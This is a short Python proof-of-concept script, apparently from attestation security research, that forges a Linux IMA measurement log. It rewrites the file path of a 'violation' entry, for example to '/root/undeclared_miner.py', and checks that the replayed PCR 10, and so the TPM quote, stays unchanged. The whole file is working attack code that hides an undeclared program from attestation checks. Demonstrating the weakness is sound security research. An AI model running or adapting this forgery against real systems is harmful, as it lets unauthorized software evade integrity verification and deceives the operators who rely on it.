"""Rename one violation entry in a genuine measurement log to an undeclared program, without touching the register.

    python build_forgery.py <genuine ima.bin> <forged ima.bin> [entry index] [new path]

A violation is IMA recording that it could not measure a file. The log entry carries an all-zero SHA-1
template digest and an all-zero file digest, and the kernel extends every PCR bank with all ones whatever
the entry says. So the path inside a violation entry is covered by nothing: rewriting it leaves the replayed
PCR 10, and therefore the quote, unchanged. This script rewrites the path field of one violation entry,
keeps the all-zero digest field, and checks that the replay is identical before and after.

Defaults: entry 1112 of h100-run1/accept (originally /var/lib/waagent/logcollector/results.txt), renamed
to /root/undeclared_miner.py.
"""

import struct
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[3] / "gpu"))
from lib_ima import parse_binary_log, replay  # noqa: E402


def serialize(entries):
    out = bytearray()
    for e in entries:
        name = e.name.encode()
        out += struct.pack("<I", e.pcr) + e.sha1_digest
        out += struct.pack("<I", len(name)) + name
        out += struct.pack("<I", len(e.data)) + e.data
    return bytes(out)


def main():
    src, dst = Path(sys.argv[1]), Path(sys.argv[2])
    index = int(sys.argv[3]) if len(sys.argv) > 3 else 1112
    new_path = sys.argv[4] if len(sys.argv) > 4 else "/root/undeclared_miner.py"

    blob = src.read_bytes()
    entries = parse_binary_log(blob)
    assert serialize(entries) == blob, "parser round trip is not byte exact"
    e = entries[index]
    assert e.is_violation, f"entry {index} is not a violation"
    old_digest, old_path = e.file_digest_and_path()

    fields = e.fields()
    fields[1] = new_path.encode() + b"\x00"
    e.data = b"".join(struct.pack("<I", len(f)) + f for f in fields)

    forged = serialize(entries)
    before = replay(parse_binary_log(blob))
    after = replay(parse_binary_log(forged))
    new_digest, new_path_read = parse_binary_log(forged)[index].file_digest_and_path()
    print(f"entry {index}: {old_path} -> {new_path_read}")
    print(f"recorded digest unchanged: {old_digest == new_digest} ({new_digest[:24]}...)")
    print(f"replayed PCR 10 before {before}")
    print(f"replayed PCR 10 after  {after}")
    assert before == after, "replay changed"
    dst.parent.mkdir(parents=True, exist_ok=True)
    dst.write_bytes(forged)
    print(f"wrote {dst} ({len(forged)} bytes, genuine {len(blob)} bytes)")


if __name__ == "__main__":
    main()
